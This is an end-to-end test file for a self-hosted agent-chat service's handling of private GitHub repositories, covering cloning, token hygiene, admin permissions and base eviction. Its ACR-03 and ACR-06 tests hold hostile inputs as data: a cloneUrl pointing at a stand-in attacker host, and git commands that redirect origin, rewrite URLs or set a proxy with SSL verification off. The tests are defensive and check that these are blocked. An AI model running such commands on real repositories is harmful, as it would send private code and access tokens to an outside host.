/**
 * T40 rows ACR-01, 02, 03, 06, 08, 11, 12 and 13, on the self-hosted build.
 *
 * The repository is private. Git reaches it over https through a proxy that
 * writes down every host it is asked for, and the agent runs in a real runner.
 */
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";

import { afterAll, beforeAll, describe, expect, it } from "vitest";

import { allStateRows } from "../../../../../../scripts/testing/postgres-state/state-store.mjs";

import {
  agentPrompt,
  readTree,
  startSelfHostedRunner,
  startTestConsole,
  type AgentStep,
  type ConsolePerson,
  type SelfHostedRunner,
  type TestConsole,
} from "../../../../e2e-cloud/helpers/paired-computer";
import {
  startPrivateGitHost,
  ATTACKER_HOST,
  type PrivateGitHost,
} from "../../../../e2e-cloud/helpers/private-git-host";
import {
  startScreenServer,
  type ScreenServer,
} from "../../../../e2e-cloud/helpers/agent-chat-screen";
import { clearCowProbeCacheForTests } from "@/lib/managed/live/agent-chat-repo-materialize";
import type { AgentChatSession } from "@/lib/managed/live/agent-session-journal";

const ORG = "org_self_hosted_repos";
const REPO = "acme/private-app";

describe("private repositories on the self-hosted build", () => {
  let github: PrivateGitHost;
  let cloud: TestConsole;
  let runner: SelfHostedRunner;
  let screen: ScreenServer;
  let admin: ConsolePerson;
  let member: ConsolePerson;
  let repositoryId: string;
  let firstCommit: string;

  beforeAll(async () => {
    github = await startPrivateGitHost();
    firstCommit = github.addRepository(REPO, { "README.md": "private\n" });
    cloud = await startTestConsole({ orgIds: [ORG], hosted: false, env: github.gitEnv });
    mkdirSync(join(cloud.home, "vault"), { recursive: true });
    writeFileSync(
      join(cloud.home, "vault", "providers.json"),
      JSON.stringify({ githubToken: github.token })
    );
    runner = await startSelfHostedRunner(cloud);
    runner.installAgent("claude-agent-acp");
    admin = await cloud.person({ orgId: ORG, name: "root", role: "Admin" });
    member = await cloud.person({ orgId: ORG, name: "max" });
    const added = await cloud.chat(admin, { action: "add_repository", fullName: REPO });
    expect(added.status, added.text).toBe(200);
    repositoryId = added.body.repository.id;
    screen = await startScreenServer(cloud);
  }, 90_000);

  afterAll(async () => {
    await screen?.close();
    await runner?.close();
    await cloud?.close();
    await github?.close();
  });

  const leaf = (id: string) => join(cloud.home, "Dashboard", "agent-workspaces", id);

  async function turn(
    person: ConsolePerson,
    steps: readonly AgentStep[],
    extra: Record<string, unknown> = {}
  ): Promise<AgentChatSession> {
    const sent = await cloud.chat(person, {
      prompt: agentPrompt("work on it", steps),
      providerId: "claude",
      modelId: "Agent default",
      ...("sessionId" in extra
        ? {}
        : { repository: { fullName: REPO, ref: "main" }, repositoryId }),
      ...extra,
    });
    expect(sent.status, sent.text).toBe(200);
    return cloud.waitForThread(
      ORG,
      sent.body.session.id,
      (thread) => thread.status === "idle" || thread.status === "blocked"
    );
  }

  async function shownRepository(person: ConsolePerson, thread: AgentChatSession) {
    const page = await screen.open(person);
    await page.getByTestId(`agent-chat-session-${thread.id}`).click();
    const line = page.getByTestId("agent-chat-repository");
    await line.waitFor();
    const text = { line: await line.innerText(), page: await page.locator("body").innerText() };
    await page.context().close();
    return text;
  }

  it("clones a private repository an admin added when a member opens a chat on it (ACR-01)", async () => {
    const thread = await turn(member, [{ run: "cat README.md" }, { say: "done" }]);
    expect(thread.reason).toBeNull();
    expect(thread.createdByUserId).toBe(member.userId);
    expect(thread.repository).toMatchObject({
      fullName: REPO,
      ref: "main",
      headSha: firstCommit,
      baseHeadSha: firstCommit,
      materialization: "worktree",
    });
    expect(runner.agentLog().find((row) => row.type === "ran")?.stdout).toBe("private\n");
    // GitHub turned git away until it logged in, so this repository really is private.
    expect(github.requests.some((row) => !row.authorized)).toBe(true);
    expect(github.requests.some((row) => row.authorized)).toBe(true);
    expect((await shownRepository(member, thread)).line).toBe(
      `${REPO}@main · ${firstCommit.slice(0, 7)} · worktree`
    );

    // Someone pushes. The next thread starts from the new revision, which also needs the login.
    const newer = github.commit(REPO, { "README.md": "private, second\n" }, "second");
    const next = await turn(member, [{ run: "cat README.md" }]);
    expect(next.repository).toMatchObject({ headSha: newer, baseHeadSha: newer });
    expect(next.repository?.refreshNote ?? null).toBeNull();
    expect(runner.agentLog().findLast((row) => row.type === "ran")?.stdout).toBe(
      "private, second\n"
    );
  }, 90_000);

  it("leaves no part of the GitHub token in the checkout or its git config (ACR-02)", async () => {
    const before = github.requests.length;
    const thread = await turn(member, [{ say: "done" }]);
    // The token was in the org vault and git used it. Without that this proves nothing.
    expect(github.requests.slice(before).some((row) => row.authorized)).toBe(true);
    const vault = join(cloud.home, "vault", "providers.json");
    const start = github.token.slice(0, 8);
    expect(readFileSync(vault, "utf8")).toContain(start);

    const checkout = readTree(leaf(thread.id));
    const base = join(cloud.home, "Dashboard", "repo-bases", repositoryId);
    expect(checkout.some((file) => file.path.endsWith("README.md"))).toBe(true);
    const everything = [
      ...checkout,
      ...readTree(base),
      ...readTree(cloud.home),
      ...(await allStateRows()),
    ];
    expect(everything.filter((file) => file.path !== vault && file.text.includes(start))).toEqual(
      []
    );
    const config = readFileSync(join(base, ".git", "config"), "utf8");
    expect(/^\s*url = (.+)$/m.exec(config)?.[1]).toBe(`https://github.com/${REPO}.git`);
    expect(config).not.toMatch(/@github|x-access-token|extraheader|credential/i);
    for (const row of runner.agentLog()) expect(JSON.stringify(row)).not.toContain(start);
  }, 60_000);

  it("ignores a clone address in the request and never contacts that host (ACR-03)", async () => {
    github.contacted.length = 0;
    const attacker = `https://${ATTACKER_HOST}/x.git`;
    const thread = await turn(member, [{ run: "git remote get-url origin" }], {
      repository: { fullName: REPO, ref: "main", cloneUrl: attacker },
      repositoryId: undefined,
    });
    expect(thread.status, thread.reason ?? "").toBe("idle");
    expect(thread.repository?.cloneUrl).toBe(`https://github.com/${REPO}.git`);
    expect(
      runner
        .agentLog()
        .findLast((row) => row.type === "ran")
        ?.stdout?.trim()
    ).toBe(`https://github.com/${REPO}.git`);
    expect([...new Set(github.contacted)]).toEqual(["github.com"]);
    expect(github.stolen).toEqual([]);
  }, 60_000);

  it("gives two threads on one branch their own folders, and both run turns (ACR-08)", async () => {
    const steps = (name: string): AgentStep[] => [
      { write: "who.txt", content: name },
      { wait: 1_500 },
      { run: "cat who.txt README.md" },
      { say: `${name} finished` },
    ];
    const [first, second] = await Promise.all([
      turn(member, steps("first")),
      turn(admin, steps("second")),
    ]);
    const rows = runner.agentLog();
    const readme = github.git(REPO, "show", "main:README.md");
    for (const [name, thread] of [
      ["first", first],
      ["second", second],
    ] as const) {
      expect(thread.status, thread.reason ?? "").toBe("idle");
      expect(JSON.stringify(thread)).not.toContain("already checked out");
      expect(thread.messages.findLast((row) => row.role === "agent")?.text).toBe(
        `${name} finished`
      );
      const ran = rows.find((row) => row.type === "ran" && row.stdout?.startsWith(name));
      expect(ran?.stdout).toBe(`${name}${readme}`);
      expect(readFileSync(join(leaf(thread.id), "who.txt"), "utf8")).toBe(name);
    }
    const prompts = rows.filter((row) => row.type === "prompt").slice(-2);
    const ends = rows.filter((row) => row.type === "finished").slice(-2);
    expect(prompts[1]!.at, "both turns ran at the same time").toBeLessThan(ends[0]!.at);
  }, 60_000);

  it("falls back to a worktree and says so when the disk has no copy-on-write (ACR-13)", async () => {
    clearCowProbeCacheForTests();
    const copies = join(runner.binDir, "copies.log");
    writeFileSync(
      join(runner.binDir, "cp"),
      `#!/bin/sh\necho "$*" >> "${copies}"\ncase "$*" in *--reflink=always*) exit 1;; esac\nexec /bin/cp "$@"\n`,
      { mode: 0o755 }
    );
    const thread = await turn(member, [{ say: "done" }]);
    expect(readFileSync(copies, "utf8")).toContain("--reflink=always");
    expect(thread.repository?.materialization).toBe("worktree");
    expect(readFileSync(join(leaf(thread.id), ".git"), "utf8")).toMatch(/^gitdir: /);
    const shown = await shownRepository(member, thread);
    expect(shown.line).toMatch(/ · worktree$/);
    const setup = await screen.open(admin, { page: "setup" });
    const pages = [shown.page, await setup.locator("body").innerText()];
    await setup.context().close();
    for (const text of pages) expect(text).not.toMatch(/copy-on-write|\bcow\b|reflink/i);
  }, 60_000);

  it("lets only an admin add, refresh, or remove a repository (ACR-12)", async () => {
    const listed = async () =>
      (await cloud.call(admin, "GET", "/api/managed/agent-chat?listRepos=1")).body.repositories as {
        id?: string;
        fullName: string;
        source: string;
      }[];
    const registry = async () => (await listed()).filter((row) => row.source === "registry");
    const before = await registry();
    const gitRequests = () => github.requests.filter((row) => row.path.startsWith("/acme/")).length;
    const requestsBefore = gitRequests();
    for (const body of [
      { action: "add_repository", fullName: "acme/other" },
      { action: "ensure_repository_base", repositoryId },
      { action: "remove_repository", repositoryId },
    ]) {
      const refused = await cloud.chat(member, body);
      expect({ action: body.action, status: refused.status }).toEqual({
        action: body.action,
        status: 403,
      });
    }
    expect(await registry()).toEqual(before);
    expect(gitRequests()).toBe(requestsBefore);

    github.addRepository("acme/other", { "a.txt": "a\n" });
    const added = await cloud.chat(admin, { action: "add_repository", fullName: "acme/other" });
    expect(added.status).toBe(200);
    const other = added.body.repository.id as string;
    const refreshed = await cloud.chat(admin, {
      action: "ensure_repository_base",
      repositoryId: other,
    });
    expect(refreshed.status, refreshed.text).toBe(200);
    const removed = await cloud.chat(admin, { action: "remove_repository", repositoryId: other });
    expect(removed.status).toBe(200);
    expect(await registry()).toEqual(before);
  }, 60_000);

  it("refuses to evict a base and names the threads that still use it (ACR-11)", async () => {
    github.addRepository("acme/evict", { "a.txt": "a\n" });
    const added = await cloud.chat(admin, { action: "add_repository", fullName: "acme/evict" });
    const evictId = added.body.repository.id as string;
    const thread = await turn(member, [{ say: "done" }], {
      repository: { fullName: "acme/evict", ref: "main" },
      repositoryId: evictId,
    });
    const base = join(cloud.home, "Dashboard", "repo-bases", evictId);
    const evict = () =>
      cloud.chat(admin, { action: "evict_repository_base", repositoryId: evictId });

    const heldByWorktree = await evict();
    expect(heldByWorktree.status).toBe(400);
    expect(heldByWorktree.body.error).toContain("1 worktree(s) still point at it");
    expect(heldByWorktree.body.error).toContain(thread.id);

    // The folder is gone but the thread is still open on this repository.
    execFileSync("git", ["worktree", "remove", "--force", leaf(thread.id)], { cwd: base });
    const heldByThread = await evict();
    expect(heldByThread.status).toBe(400);
    expect(heldByThread.body.error).toContain("1 session(s) still bind this repository");
    expect(heldByThread.body.error).toContain(thread.id);
    expect(existsSync(join(base, ".git"))).toBe(true);

    await cloud.chat(member, { action: "delete_session", sessionId: thread.id });
    const evicted = await evict();
    expect(evicted.status, evicted.text).toBe(200);
    expect(existsSync(base)).toBe(false);
  }, 60_000);

  // Last: each of these leaves the shared copy refusing to refresh until it is repaired.
  it("never contacts another host, or sends the token, after an agent changes git's address (ACR-06)", async () => {
    const evil = `https://${ATTACKER_HOST}/acme/private-app.git`;
    const base = join(cloud.home, "Dashboard", "repo-bases", repositoryId);
    const attacks: { readonly change: string; readonly undo: string; readonly says: string }[] = [
      {
        change: `git remote set-url origin ${evil}`,
        undo: `git remote set-url origin https://github.com/${REPO}.git`,
        says: `Workspace origin ${evil} does not match derived https://github.com/${REPO}.git`,
      },
      {
        change: `git config url.https://${ATTACKER_HOST}/.insteadOf https://github.com/`,
        undo: `git config --remove-section url.https://${ATTACKER_HOST}/`,
        says: `Workspace origin ${evil} does not match derived https://github.com/${REPO}.git`,
      },
      {
        change: `git config http.proxy https://${ATTACKER_HOST} && git config http.sslVerify false`,
        undo: "git config --remove-section http",
        says: "has a git setting that can redirect a fetch (http.proxy)",
      },
    ];
    for (const attack of attacks) {
      const thread = await turn(member, [{ run: attack.change }]);
      const changed = runner.agentLog().findLast((row) => row.type === "ran")!;
      expect(changed.status, changed.stderr).toBe(0);
      if (attack.change.includes("remote set-url")) {
        const effective = execFileSync("git", ["ls-remote", "--get-url", "origin"], {
          cwd: leaf(thread.id),
          env: { ...process.env, GIT_CONFIG_GLOBAL: "/dev/null" },
          encoding: "utf8",
        });
        expect(effective.trim()).toBe(evil);
      }
      github.contacted.length = 0;
      const prompts = runner.agentLog().filter((row) => row.type === "prompt").length;
      const after = await turn(member, [{ say: "should not run" }], { sessionId: thread.id });
      expect(github.contacted).toEqual([]);
      expect(github.stolen).toEqual([]);
      expect(after.status).toBe("blocked");
      expect(after.reason).toContain(attack.says);
      expect(runner.agentLog().filter((row) => row.type === "prompt")).toHaveLength(prompts);
      // Another person's new thread shares the same copy, so it must not leak either.
      const other = await turn(admin, [{ say: "should not run" }]);
      expect(other.status).toBe("blocked");
      expect(github.contacted).toEqual([]);
      expect(github.stolen).toEqual([]);
      execFileSync("bash", ["-c", attack.undo], { cwd: base });
      const repaired = await turn(admin, [{ say: "works again" }]);
      expect(repaired.status, repaired.reason ?? "").toBe("idle");
    }
  }, 90_000);
});
